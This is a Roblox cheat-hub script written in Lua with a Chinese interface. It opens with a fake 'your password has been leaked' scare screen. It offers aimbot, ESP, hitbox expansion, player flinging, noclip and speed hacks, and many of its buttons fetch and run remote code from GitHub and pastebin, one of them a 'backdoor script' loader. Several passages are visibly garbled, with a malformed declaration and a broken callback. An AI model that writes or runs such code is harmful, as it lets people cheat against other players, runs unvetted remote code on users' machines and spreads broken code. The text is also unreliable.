
spawn(function()
    local musicIDs = {
        "rbxassetid://119719716898695",
        "rbxassetid://88304207692432",
        "rbxassetid://114372452919028",
        "rbxassetid://126774078187195",
        "rbxassetid://12484558101360",
        "rbxassetid://8449305114",
        "rbxassetid://8324338507"
    }

    local randomMusicID = musicIDs[math.random(1, #musicIDs)]

    local music = Instance.new("Sound")
    music.SoundId = randomMusicID
    music.Volume = 1
    music.Looped = false
    music.Parent = game:GetService("CoreGui")
    music:Play()

    music.Ended:Connect(function()
        music:Destroy()
    end)

    local welcomeGui = Instance.new("ScreenGui")
    welcomeGui.Name = "WelcomeGui"
    welcomeGui.ResetOnSpawn = false
    welcomeGui.Parent = game:GetService("CoreGui")

    local bg = Instance.new("Frame")
    bg.Size = UDim2.new(1, 0, 1, 0)
    bg.BackgroundColor3 = Color3.new(0, 0, 0)
    bg.BorderSizePixel = 0
    bg.Parent = welcomeGui

    local textLabel = Instance.new("TextLabel")
    textLabel.Size = UDim2.new(0, 400, 0, 60)
    textLabel.Position = UDim2.new(0.5, -200, 0.5, -30)
    textLabel.BackgroundTransparency = 1
    textLabel.Font = Enum.Font.GothamBlack
    textLabel.Text = "恭喜你账号密码已泄露"
    textLabel.TextSize = 48
    textLabel.TextColor3 = Color3.new(1, 1, 1)
    textLabel.Parent = bg

    local stroke = Instance.new("UIStroke")
    stroke.Thickness = 5
    stroke.Transparency = 1
    stroke.Color = Color3.new(1, 0.5, 0)
    stroke.Enabled = true
    stroke.Parent = textLabel

    local colors = {
        Color3.new(1, 0, 0),
        Color3.new(1, 0.5, 0),
        Color3.new(1, 1, 0),
        Color3.new(0, 1, 0),
        Color3.new(0, 0.5, 1),
        Color3.new(0.5, 0, 1)
    }

    local startTime = tick()
    while tick() - startTime < 3 do
        local elapsed = tick() - startTime
        local colorIndex = math.floor(elapsed / 0.3) % #colors + 1
        textLabel.TextColor3 = colors[colorIndex]
        stroke.Color = colors[colorIndex]
        wait()
    end

    local fadeStart = tick()
    while tick() - fadeStart < 1 do
        local alpha = 1 - (tick() - fadeStart)
        bg.BackgroundTransparency = 1 - alpha
        textLabel.TextTransparency = 1 - alpha
        stroke.Transparency = 1 - alpha * 0.9
        wait()
    end

    welcomeGui:Destroy()
end)

local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")
local RunService = game:GetService("RunService")
local TeleportService = game:GetService("TeleportService")
local HttpService = game:GetService("HttpService")
local StarterGui = game:GetService("StarterGui")
local VirtualUser = game:GetService("VirtualUser")
local LocalPlayer = Players.LocalPlayer
local CurrentCamera = Workspace.CurrentCamera

-- 加载 UI 库
local UI_Library_URL = "https://raw.githubusercontent.com/114514lzkill/ui/refs/heads/main/ui.lua"
local Library = loadstring(game:HttpGet(UI_Library_URL))()

local Window = Library:CreateWindow({
    ["Folder"] = "MyTestHub",
    ["Title"] = "悲脚本",
    ["Author"] = "灵动岛的话等我开智再做吧",
    ["Icon"] = "rbxassetid://7734068321",
    HideSearchBar = false,
})

local Tab_Notice = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "公告",
    ["Icon"] = "rbxassetid://115466270141583",
})

Tab_Notice:Section({
    TextSize = 17,
    ["Title"] = "作者QQ791831924，QQ群1074791257",
    TextXAlignment = "Left",
})

local Tab_General = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "通用",
    ["Icon"] = "rbxassetid://18520370419",
})

Tab_General:Button({
    ["Title"] = "反挂机",
    ["Desc"] = "反挂机踢出",
    ["Callback"] = function()
        print("Anti Afk On")
        LocalPlayer.Idled:Connect(function()
            VirtualUser:Button2Down(Vector2.new(0, 0), CurrentCamera.CFrame)
            wait(1)
            VirtualUser:Button2Up(Vector2.new(0, 0), CurrentCamera.CFrame)
        end)
        StarterGui:SetCore("SendNotification", {
            ["Title"] = "反挂机2已开启",
            ["Text"] = "虽然不知道有没有增强",
            ["Duration"] = 5,
        })
    end
})

Tab_General:Button({
    ["Title"] = "翻译",
    ["Desc"] = "独家",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/fhjhcfhhj/hjhdujb/refs/heads/main/%E6%82%B2%E9%A3%9E%E8%A1%8C.txt"))()
    end
})

Tab_General:Button({
    ["Title"] = "飞行",
    ["Desc"] = "普通飞行",
    ["Callback"] = function()
    StrokeThickness = 2,
    Title = "打开",
    Color = ColorSequence.new(Color3.fromHex("00D1FF"), Color3.fromHex("FF6B9D")),
    Draggable = true,
    Icon = "globe",
    CornerRadius = UDim.new(0, 12),
})

local translationEnabled = false
local translationSpeed = 2
local translatedTexts = {}
local heartbeatConnection = nil

local function translateText(text)
    if not text or text == "" or #text < 2 then
        return nil
    end
    
    if translatedTexts[text] then
        return translatedTexts[text]
    end
    
    local success, result = pcall(function()
        local url = "https://translate.googleapis.com/translate_a/single?client=gtx&sl=auto&tl=zh-CN&dt=t&q=" .. HttpService:UrlEncode(text)
        local response = game:HttpGet(url)
        local decoded = HttpService:JSONDecode(response)
        if decoded and decoded[1] and decoded[1][1] and decoded[1][1][1] then
            return decoded[1][1][1]
        end
        return nil
    end)
    
    if success and result then
        translatedTexts[text] = result
        return result
    end
    
    return nil
end

local function isEnglish(text)
    if not text or text == "" then
        return false
    end
    local englishCount = 0
    local totalCount = 0
    for char in text:gmatch(".") do
        local byte = string.byte(char)
        if byte then
            totalCount = totalCount + 1
            if (byte >= 65 and byte <= 90) or (byte >= 97 and byte <= 122) then
                englishCount = englishCount + 1
            end
        end
    end
    if totalCount == 0 then
        return false
    end
    return (englishCount / totalCount) > 0.5
end

local function processTextObject(textObject)
    if not translationEnabled then
        return
    end
    
    if not textObject:IsA("TextLabel") and not textObject:IsA("TextButton") and not textObject:IsA("TextBox") then
        return
    end
    
    local originalText = textObject.Text
    if not originalText or originalText == "" then
        return
    end
    
    if not isEnglish(originalText) then
        return
    end
    
    local translatedText = translateText(originalText)
    if translatedText and translatedText ~= originalText then
        textObject.Text = translatedText
    end
end

local function scanAndTranslate(parent)
    if not translationEnabled then
        return
    end
    
    for _, descendant in pairs(parent:GetDescendants()) do
        if descendant:IsA("TextLabel") or descendant:IsA("TextButton") or descendant:IsA("TextBox") then
            task.spawn(function()
                processTextObject(descendant)
            end)
        end
    end
end

local function onDescendantAdded(descendant)
    if not translationEnabled then
        return
    end
    
    if descendant:IsA("TextLabel") or descendant:IsA("TextButton") or descendant:IsA("TextBox") then
        task.delay(0.1, function()
            processTextObject(descendant)
        end)
    end
end

local playerGuiConnection = nil
local coreGuiConnection = nil

local function startTranslation()
    if playerGuiConnection then
        playerGuiConnection:Disconnect()
    end
    if coreGuiConnection then
        coreGuiConnection:Disconnect()
    end
    if heartbeatConnection then
        heartbeatConnection:Disconnect()
    end
    
    local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")
    
    playerGuiConnection = PlayerGui.DescendantAdded:Connect(onDescendantAdded)
    coreGuiConnection = CoreGui.DescendantAdded:Connect(onDescendantAdded)
    
    local lastScanTime = tick()
    local scanInterval = 1.5 / translationSpeed
    
    heartbeatConnection = RunService.Heartbeat:Connect(function(deltaTime)
        if not translationEnabled then
            return
        end
        
        local currentTime = tick()
        local timeSinceLastScan = currentTime - lastScanTime
        
        if timeSinceLastScan >= scanInterval then
            lastScanTime = currentTime
            
            task.spawn(function()
                scanAndTranslate(PlayerGui)
            end)
            
            pcall(function()
                for _, gui in pairs(CoreGui:GetChildren()) do
                    if gui:IsA("ScreenGui") then
                        task.spawn(function()
                            scanAndTranslate(gui)
                        end)
                    end
                end
            end)
        end
    end)
    
    scanAndTranslate(PlayerGui)
    
    pcall(function()
        for _, gui in pairs(CoreGui:GetChildren()) do
            if gui:IsA("ScreenGui") then
                scanAndTranslate(gui)
            end
        end
    end)
end

local function stopTranslation()
    if playerGuiConnection then
        playerGuiConnection:Disconnect()
        playerGuiConnection = nil
    end
    if coreGuiConnection then
        coreGuiConnection:Disconnect()
        coreGuiConnection = nil
    end
    if heartbeatConnection then
        heartbeatConnection:Disconnect()
        heartbeatConnection = nil
    end
end

local Tab = Window:Tab({
    Title = "自动翻译",
    Icon = "languages",
})

Tab:Section({
    Title = "注意:请先加载此脚本开启翻译 再加载你需要翻译的脚本",
})

Tab:Section({
    Title = "小部分特殊UI无法翻译",
})

Tab:Toggle({
    Title = "启用自动翻译",
    Default = false,
    Callback = function(value)
        translationEnabled = value
        
        if translationEnabled then
            startTranslation()
        else
            stopTranslation()
        end
    end,
})

Tab:Slider({
    Title = "翻译速度",
    Value = {
        Min = 1,
        Default = 2,
        Max = 5,
    },
    Callback = function(value)
        translationSpeed = value
    end,
})

Tab_General:Button({
    ["Title"] = "开启玩家进出服务器提示",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/boyscp/scriscriptsc/main/bbn.lua"))()
    end
})

-- 速度锁定系统（16 时恢复游戏控制，非 16 强制锁定）
local targetSpeed = 16
local currentHumanoid = nil

local function lockSpeed()
    if currentHumanoid and currentHumanoid.Health > 0 then
        if targetSpeed ~= 16 then
            currentHumanoid.WalkSpeed = targetSpeed
        end
    end
end

local function onCharacterAdded(character)
    local humanoid = character:WaitForChild("Humanoid")
    currentHumanoid = humanoid
    if targetSpeed ~= 16 then
        humanoid.WalkSpeed = targetSpeed
    end
end

if LocalPlayer.Character then
    onCharacterAdded(LocalPlayer.Character)
end
LocalPlayer.CharacterAdded:Connect(onCharacterAdded)
RunService.Heartbeat:Connect(lockSpeed)

Tab_General:Slider({
    ["Title"] = "速度（已锁定）",
    ["Step"] = 1,
    ["Value"] = { Min = 16, Default = 16, Max = 1000 },
    ["Callback"] = function(Value)
        local speed = type(Value) == "table" and Value[1] or Value
        targetSpeed = speed
        if currentHumanoid and currentHumanoid.Health > 0 then
            if targetSpeed == 16 then
                currentHumanoid.WalkSpeed = 16
            else
                currentHumanoid.WalkSpeed = targetSpeed
            end
        end
    end
})

Tab_General:Slider({
    ["Title"] = "跳跃设置",
    ["Step"] = 1,
    ["Value"] = { Min = 50, Default = 50, Max = 200 },
    ["Callback"] = function(Value)
        local jump = type(Value) == "table" and Value[1] or Value
        if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then
            LocalPlayer.Character.Humanoid.JumpPower = jump
        end
    end
})

Tab_General:Slider({
    ["Title"] = "头部大小",
    ["Step"] = 0.1,
    ["Value"] = { Min = 0.5, Default = 1, Max = 100 },
    ["Callback"] = function(Value)
        local size = type(Value) == "table" and Value[1] or Value
        if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Head") then
            LocalPlayer.Character.Head.Size = Vector3.new(size, size, size)
        end
    end
})

Tab_General:Slider({
    ["Title"] = "重力设置",
    ["Step"] = 1,
    ["Value"] = { Min = 0, Default = 196.2, Max = 196.2 },
    ["Callback"] = function(Value)
        local grav = type(Value) == "table" and Value[1] or Value
        Workspace.Gravity = grav
    end
})

Tab_General:Slider({
    ["Title"] = "超广角设置",
    ["Step"] = 1,
    ["Value"] = { Min = 20, Default = 70, Max = 120 },
    ["Callback"] = function(Value)
        local fov = type(Value) == "table" and Value[1] or Value
        CurrentCamera.FieldOfView = fov
    end
})

Tab_General:Button({
    ["Title"] = "重新加入服务器",
    ["Callback"] = function()
        TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId, LocalPlayer)
    end
})

Tab_General:Button({
    ["Title"] = "离开服务器",
    ["Callback"] = function()
        game:Shutdown()
    end
})

Tab_General:Button({
    ["Title"] = "帧率显示",
    ["Callback"] = function()
        if LocalPlayer.PlayerGui:FindFirstChild("FPSGui") then return end
        local ScreenGui = Instance.new("ScreenGui")
        ScreenGui.Name = "FPSGui"
        ScreenGui.ResetOnSpawn = false
        ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        local TextLabel = Instance.new("TextLabel")
        TextLabel.Size = UDim2.new(0, 100, 0, 50)
        TextLabel.Position = UDim2.new(0, 10, 0, 10)
        TextLabel.BackgroundTransparency = 1
        TextLabel.Font = Enum.Font.SourceSansBold
        TextLabel.Text = "帧率: 0"
        TextLabel.TextSize = 20
        TextLabel.TextColor3 = Color3.new(1, 1, 1)
        TextLabel.Parent = ScreenGui
        ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
        RunService.RenderStepped:Connect(function()
            TextLabel.Text = "帧率: " .. math.floor(1 / RunService.RenderStepped:Wait())
        end)
    end
})

Tab_General:Button({
    ["Title"] = "时间显示",
    ["Callback"] = function()
        if game.CoreGui:FindFirstChild("LBLG") then return end
        local ScreenGui = Instance.new("ScreenGui")
        ScreenGui.Name = "LBLG"
        ScreenGui.Parent = game.CoreGui
        local TextLabel = Instance.new("TextLabel")
        TextLabel.Name = "LBL"
        TextLabel.Parent = ScreenGui
        TextLabel.BackgroundTransparency = 1
        TextLabel.Position = UDim2.new(0.75, 0, 0.01, 0)
        TextLabel.Size = UDim2.new(0, 133, 0, 30)
        TextLabel.Font = Enum.Font.GothamSemibold
        TextLabel.TextColor3 = Color3.new(1, 1, 1)
        TextLabel.TextScaled = true
        TextLabel.TextSize = 14
        spawn(function()
            while true do
                TextLabel.Text = "北京时间:" .. os.date("%H时%M分%S秒")
                wait(1)
            end
        end)
    end
})

Tab_General:Button({
    ["Title"] = "重开",
    ["Callback"] = function()
        if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then
            LocalPlayer.Character.Humanoid.Health = 0
        end
    end
})

Tab_General:Button({
    ["Title"] = "键盘",
    ["Callback"] = function()
    loadstring(game:HttpGet("https://gist.githubusercontent.com/RedZenXYZ/4d80bfd70ee27000660e4bfa7509c667/raw/da903c570249ab3c0c1a74f3467260972c3d87e6/KeyBoard%2520From%2520Ohio%2520Fr%2520Fr"))()
end
})

Tab_General:Button({
    ["Title"] = "后门脚本",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/iK4oS/backdoor.exe/v6x/source.lua"))()
    end
})

Tab_General:Button({
    ["Title"] = "飞檐走壁",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastebin.com/raw/zXk4Rq2r"))()
    end
})

Tab_General:Button({
    ["Title"] = "撸管脚本r15",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastefy.app/YZoglOyJ/raw"))()
    end
})

Tab_General:Button({
    ["Title"] = "撸管脚本r6",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastefy.app/wa3v2Vgm/raw"))()
    end
})

Tab_General:Button({
    ["Title"] = "快速旋转",
    ["Callback"] = function()
        spawn(function()
            local Character = LocalPlayer.Character
            local Humanoid = Character and Character:FindFirstChild("Humanoid")
            if not Humanoid then return end
            local anim = Instance.new("Animation")
            anim.AnimationId = "rbxassetid://507776043"
            local track = Humanoid:LoadAnimation(anim)
            track:Play()
            track:AdjustSpeed(0)
            if Character:FindFirstChild("Animate") then
                Character.Animate.Disabled = true
            end
            local sound = Instance.new("Sound")
            sound.SoundId = "rbxassetid://8114290584"
            sound.Volume = 0
            sound.Parent = Workspace
            sound:Play()
            wait()
            local bav = Instance.new("BodyAngularVelocity")
            bav.Parent = Character.HumanoidRootPart
            bav.MaxTorque = Vector3.new(0, math.huge, 0)
            bav.AngularVelocity = Vector3.new(0, 30, 0)
            wait(3.5)
        end)
    end
})

Tab_General:Button({
    ["Title"] = "极速旋转",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastebin.com/raw/ckiGL34v"))()
    end
})

Tab_General:Button({
    ["Title"] = "锁定视角",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastebin.com/raw/gdLR5Z7X"))()
    end
})

Tab_General:Button({
    ["Title"] = "无限跳",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://pastebin.com/raw/V5PQy3y0", true))()
    end
})

Tab_General:Button({
    ["Title"] = "穿墙(可关闭)",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/TtmScripter/OtherScript/main/Noclip"))()
    end
})

Tab_General:Button({
    ["Title"] = "选人甩飞（需要输入别人的名字）",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/GhostPlayer352/Test4/main/Auto%20Fling%20Player"))()
    end
})

Tab_General:Button({
    ["Title"] = "飞车",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/114514lzkill/ShaFLY/refs/heads/main/ShaVFLY.lua"))()
    end
})

Tab_General:Button({
    ["Title"] = "甩飞",
    ["Callback"] = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/114514lzkill/Shafly2.0/refs/heads/main/Shafly2.0.lua"))()
    end
})

Tab_General:Button({
    ["Title"] = "点击传送工器",
    ["Callback"] = function()
        local Mouse = LocalPlayer:GetMouse()
        local Tool = Instance.new("Tool")
        Tool.RequiresHandle = false
        Tool.Name = "[bs中心]传送工具"
        Tool.Activated:Connect(function()
            local pos = Mouse.Hit.Position + Vector3.new(0, 2.5, 0)
            if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
                LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(pos)
            end
        end)
        Tool.Parent = LocalPlayer.Backpack
    end
})


local Tab_Range = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "范围",
    ["Icon"] = "rbxassetid://87107069659024",
})

local function ResizeHitbox(size, transparency)
    _G.HeadSize = size
    _G.Disabled = true
    RunService.RenderStepped:Connect(function()
        if _G.Disabled then
            for _, player in pairs(Players:GetPlayers()) do
                if player ~= LocalPlayer then
                    pcall(function()
                        if player.Character and player.Character:FindFirstChild("HumanoidRootPart") then
                            local hrp = player.Character.HumanoidRootPart
                            hrp.Size = Vector3.new(size, size, size)
                            hrp.Transparency = transparency or 0.7
                            hrp.CanCollide = false
                        end
                    end)
                end
            end
        end
    end)
end

Tab_Range:Button({
    ["Title"] = "默认范围",
    ["Callback"] = function() ResizeHitbox(0) end
})

Tab_Range:Button({
    ["Title"] = "普通范围",
    ["Callback"] = function() ResizeHitbox(30) end
})

Tab_Range:Button({
    ["Title"] = "中等范围",
    ["Callback"] = function() ResizeHitbox(50) end
})

Tab_Range:Button({
    ["Title"] = "全图范围",
    ["Callback"] = function() ResizeHitbox(100) end
})

Tab_Range:Button({
    ["Title"] = "终极范围",
    ["Callback"] = function() ResizeHitbox(200) end
})

local Playerlocallocal Tab_A = Window:Tab({
    ["Locked"] = false,
    ["Title"] = "自瞄",
    ["Icon"] = "rbxassetid://87107069659024",
})

-- 原有自瞄变量
local AimEnabled = false
local AimRadius = 100
local AimSmoothness = 0.5
local AimPrediction = 0.05
local MaxDistance = 300
local WallCheck = true
local TeamCheck = false

local BodyPartsList = {"头部", "身体", "左肩", "右肩", "左手", "右手", "下体", "左脚", "右脚"}
local AimPart = BodyPartsList[1]
local PriorityMode = "ClosestToCrosshair"
local HideFovCircle = false
local BulbESP = false

-- 新增功能开关（边框、射线、距离、血量、名称、连接线）
local ShowOutline = false      -- 边框
local ShowBeam = false         -- 射线
local ShowDistance = false     -- 距离
local ShowHealth = false       -- 血量
local ShowName = false         -- 玩家名称
local ShowConnLine = false     -- 连接线

-- 原有FOV圈
local FovCircle = Drawing.new("Circle")
FovCircle.Visible = false
FovCircle.Color = Color3.fromRGB(255, 0, 0)
FovCircle.Thickness = 2
FovCircle.Transparency = 1
FovCircle.NumSides = 64
FovCircle.Radius = AimRadius
FovCircle.Filled = false

-- 新增：用于存储每个玩家相关ESP绘制对象的表
local playerLines = {}      -- 射线 Drawing (Line)
local playerDistTexts = {}  -- 距离 Drawing (Text)
local playerHealthTexts = {}-- 血量 Drawing (Text)
local playerNameTexts = {}  -- 名称 Drawing (Text)
local connections = {}      -- 连接线 Drawing (Line)  只画一条

-- 辅助函数：获取部位（原有）
local function getBodyPart(character, partName)
    if not character then return nil end
    local parts = {
        ["头部"] = "Head", ["身体"] = "HumanoidRootPart", ["左肩"] = "LeftUpperArm", ["右肩"] = "RightUpperArm",
        ["左手"] = "LeftHand", ["右手"] = "RightHand", ["下体"] = "LowerTorso", ["左脚"] = "LeftFoot", ["右脚"] = "RightFoot"
    }
    local fallback = {["左肩"]="Left Arm",["右肩"]="Right Arm",["左手"]="Left Arm",["右手"]="Right Arm",["左脚"]="Left Leg",["右脚"]="Right Leg",["下体"]="HumanoidRootPart"}
    local prim = parts[partName]
    if prim then local part = character:FindFirstChild(prim); if part then return part end end
    local sec = fallback[partName]
    if sec then local part = character:FindFirstChild(sec); if part then return part end end
    if partName == "下体" then return character:FindFirstChild("HumanoidRootPart") end
    return nil
end

-- 原有灯泡透视辅助函数
local function addHeadESP(character)
    if not character then return end
    local head = character:FindFirstChild("Head") or character:WaitForChild("Head", 5)
    if not head then return end
    local old = head:FindFirstChild("HeadESP")
    if old then old:Destroy() end
    local hl = Instance.new("Highlight")
    hl.Name = "HeadESP"
    hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
    hl.FillColor = Color3.fromRGB(170, 0, 255)
    hl.FillTransparency = 0.5
    hl.OutlineColor = Color3.fromRGB(255, 255, 255)
    hl.OutlineTransparency = 0.5
    hl.Adornee = head
    hl.Parent = head
end
local function removeHeadESP(character)
    if not character then return end
    local head = character:FindFirstChild("Head")
    if head then local hl = head:FindFirstChild("HeadESP"); if hl then hl:Destroy() end end
end
local function onCharAdded(player, character)
    if BulbESP then spawn(function() task.wait(0.1); addHeadESP(character) end) end
end
for _,p in ipairs(Players:GetPlayers()) do if p~=LocalPlayer then p.CharacterAdded:Connect(function(c) onCharAdded(p,c) end) end end
Players.PlayerAdded:Connect(function(p) p.CharacterAdded:Connect(function(c) onCharAdded(p,c) end) end)

-- 新增：边框功能（全角色Highlight）
local function createOutline(character)
    if not character then return end
    local hl = character:FindFirstChild("OutlineESP")
    if not hl then
        hl = Instance.new("Highlight")
        hl.Name = "OutlineESP"
        hl.DepthMode = Enum.HighlightDepthMode.Occluded
        hl.FillTransparency = 1  -- 仅显示轮廓
        hl.OutlineColor = Color3.fromRGB(0, 255, 0)
        hl.OutlineTransparency = 0
        hl.Parent = character
    end
end
local function removeOutline(character)
    if not character then return end
    local hl = character:FindFirstChild("OutlineESP")
    if hl then hl:Destroy() end
end
local function syncOutlineState()
    for _, pl in ipairs(Players:GetPlayers()) do
        if pl ~= LocalPlayer and pl.Character then
            if ShowOutline then
                createOutline(pl.Character)
            else
                removeOutline(pl.Character)
            end
        end
    end
end

-- 新增：在玩家生成时同步边框、射线等状态
local function onPlayerAdded(player)
    player.CharacterAdded:Connect(function(character)
        if ShowOutline then createOutline(character) end
        if BulbESP then spawn(function() task.wait(0.1); addHeadESP(character) end) end
    end)
end
for _, player in ipairs(Players:GetPlayers()) do
    if player ~= LocalPlayer then onPlayerAdded(player) end
end
Players.PlayerAdded:Connect(onPlayerAdded)

-- 自瞄与ESP主循环
RunService.RenderStepped:Connect(function()
    -- FOV圈可见性
    FovCircle.Visible = AimEnabled and not HideFovCircle
    FovCircle.Position = Vector2.new(CurrentCamera.ViewportSize.X/2, CurrentCamera.ViewportSize.Y/2)

    -- 如果有自瞄且本地角色存在，则计算候选目标
    local best = nil
    local candidates = {}
    if AimEnabled and LocalPlayer.Character then
        local char = LocalPlayer.Character
        local root = char:FindFirstChild("HumanoidRootPart")
        if root then
            local localTeam = LocalPlayer.Team
            local screenCenter = Vector2.new(CurrentCamera.ViewportSize.X/2, CurrentCamera.ViewportSize.Y/2)

            for _, player in pairs(Players:GetPlayers()) do
                if player ~= LocalPlayer and player.Character then
                    -- 队伍检测
                    if TeamCheck and localTeam and player.Team == localTeam then continue end

                    local targetChar = player.Character
                    local humanoid = targetChar:FindFirstChild("Humanoid")
                    if not humanoid or humanoid.Health <= 0 then continue end

                    local part = getBodyPart(targetChar, AimPart)
                    if not part then continue end

                    local pos = part.Position
                    if AimPart == "下体" and part.Name == "HumanoidRootPart" then
                        pos = pos + Vector3.new(0, -1.5, 0)
                    end

                    local dist3D = (root.Position - pos).Magnitude
                    if dist3D > MaxDistance then continue end

                    local velocity = part.Velocity
                    local predicted = pos + velocity * AimPrediction

                    if WallCheck then
                        local rayOrigin = CurrentCamera.CFrame.Position
                        local rayDirection = (predicted - rayOrigin)
                        local rayDistance = rayDirection.Magnitude
                        if rayDistance > 0.01 then
                            local rayParams = RaycastParams.new()
                            rayParams.FilterType = Enum.RaycastFilterType.Blacklist
                            rayParams.FilterDescendantsInstances = { char }
                            local rayResult = workspace:Raycast(rayOrigin, rayDirection.Unit * rayDistance, rayParams)
                            if rayResult and not rayResult.Instance:IsDescendantOf(targetChar) then continue end
                        end
                    end

                    local screenPos, onScreen = CurrentCamera:WorldToViewportPoint(predicted)
                    if onScreen then
                        local dist2D = (Vector2.new(screenPos.X, screenPos.Y) - screenCenter).Magnitude
                        if dist2D < AimRadius then
                            table.insert(candidates, {
                                player = player,
                                part = part,
                                predicted = predicted,
                                dist2D = dist2D,
                                dist3D = dist3D,
                                health = humanoid.Health,
                                name = player.Name
                            })
                        end
                    end
                end
            end

            if #candidates > 0 then
                if PriorityMode == "ClosestToCrosshair" then
                    table.sort(candidates, function(a,b) return a.dist2D < b.dist2D end)
                    best = candidates[1]
                elseif PriorityMode == "ClosestToPlayer" then
                    table.sort(candidates, function(a,b) return a.dist3D < b.dist3D end)
                    best = candidates[1]
                elseif PriorityMode == "LowestHealth" then
                    table.sort(candidates, function(a,b) return a.health < b.health end)
                    best = candidates[1]
                end

                if best then
                    local targetCF = CFrame.new(CurrentCamera.CFrame.Position, best.predicted)
                    CurrentCamera.CFrame = CurrentCamera.CFrame:Lerp(targetCF, AimSmoothness)
                end
            end
        end
    end

    -- ===================== ESP绘制部分 =====================
    local screenCenter = Vector2.new(CurrentCamera.ViewportSize.X/2, CurrentCamera.ViewportSize.Y/2)

    -- 射线、距离、血量、名称等需要遍历所有玩家
    local alivePlayers = {}
    for _, player in ipairs(Players:GetPlayers()) do
        if player ~= LocalPlayer and player.Character then
            local humanoid = player.Character:FindFirstChild("Humanoid")
            if humanoid and humanoid.Health > 0 then
                table.insert(alivePlayers, player)
            end
        end
    end

    -- 清理已下课玩家的绘制对象
    for name, obj in pairs(playerLines) do
        local found = false
        for _, p in ipairs(alivePlayers) do if p.Name == name then found = true break end end
        if not found then
            if obj then obj:Remove() end
            playerLines[name] = nil
            if playerDistTexts[name] then playerDistTexts[name]:Remove(); playerDistTexts[name] = nil end
            if playerHealthTexts[name] then playerHealthTexts[name]:Remove(); playerHealthTexts[name] = nil end
            if playerNameTexts[name] then playerNameTexts[name]:Remove(); playerNameTexts[name] = nil end
        end
    end

    -- 绘制射线
    for _, player in ipairs(alivePlayers) do
        local name = player.Name
        if ShowBeam then
            local rootPart = player.Character:FindFirstChild("HumanoidRootPart")
            if rootPart then
                local startPos = rootPart.Position
                local endPos = startPos + Vector3.new(0, 3, 0) -- 射线上端
                local startScreen, onScreen1 = CurrentCamera:WorldToViewportPoint(startPos)
                local endScreen, onScreen2 = CurrentCamera:WorldToViewportPoint(endPos)
                if onScreen1 and onScreen2 then
                    if not playerLines[name] then
                        playerLines[name] = Drawing.new("Line")
                    end
                    local line = playerLines[name]
                    line.Visible = true
                    line.From = Vector2.new(startScreen.X, startScreen.Y)
                    line.To = Vector2.new(endScreen.X, endScreen.Y)
                    line.Color = Color3.fromRGB(0, 255, 200)
                    line.Thickness = 1
                    line.Transparency = 1
                else
                    if playerLines[name] then playerLines[name].Visible = false end
                end
            end
        else
            if playerLines[name] then playerLines[name].Visible = false end
        end
    end

    -- 绘制距离、血量、名称文字
    for _, player in ipairs(alivePlayers) do
        local name = player.Name
        local character = player.Character
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        local headPart = character:FindFirstChild("Head")
        local humanoid = character:FindFirstChild("Humanoid")
        if rootPart and humanoid then
            -- 用于计算距离
            local dist = nil
            if ShowDistance and LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
                dist = (LocalPlayer.Character.HumanoidRootPart.Position - rootPart.Position).Magnitude
            end

            -- 文字显示位置放在头部上方或根部上方
            local textPosPart = headPart or rootPart
            local winPos = textPosPart.Position + Vector3.new(0, 2.5, 0)
            local screenPos, onScreen = CurrentCamera:WorldToViewportPoint(winPos)
            if onScreen then
                -- 距离
                if ShowDistance then
                    if not playerDistTexts[name] then
                        playerDistTexts[name] = Drawing.new("Text")
                    end
                    local txt = playerDistTexts[name]
                    txt.Visible = true
                    txt.Position = Vector2.new(screenPos.X, screenPos.Y)
                    txt.Color = Color3.fromRGB(255, 255, 255)
                    txt.Outline = true
                    txt.Center = true
                    txt.Size = 18
                    txt.Text = dist and string.format("%.0f m", dist) or ""
                else
                    if playerDistTexts[name] then playerDistTexts[name].Visible = false end
                end

                -- 血量
                if ShowHealth then
                    if not playerHealthTexts[name] then
                        playerHealthTexts[name] = Drawing.new("Text")
                    end
                    local txt = playerHealthTexts[name]
                    txt.Visible = true
                    txt.Position = Vector2.new(screenPos.X, screenPos.Y - 20)
                    txt.Color = Color3.fromRGB(255, 50, 50)
                    txt.Outline = true
                    txt.Center = true
                    txt.Size = 18
                    txt.Text = "HP:" .. math.floor(humanoid.Health)
                else
                    if playerHealthTexts[name] then playerHealthTexts[name].Visible = false end
                end

                -- 名称
                if ShowName then
                    if not playerNameTexts[name] then
                        playerNameTexts[name] = Drawing.new("Text")
                    end
                    local txt = playerNameTexts[name]
                    txt.Visible = true
                    txt.Position = Vector2.new(screenPos.X, screenPos.Y - 40)
                    txt.Color = Color3.fromRGB(255, 255, 0)
                    txt.Outline = true
                    txt.Center = true
                    txt.Size = 18
                    txt.Text = name
                else
                    if playerNameTexts[name] then playerNameTexts[name].Visible = false end
                end
            else
                if playerDistTexts[name] then playerDistTexts[name].Visible = false end
                if playerHealthTexts[name] then playerHealthTexts[name].Visible = false end
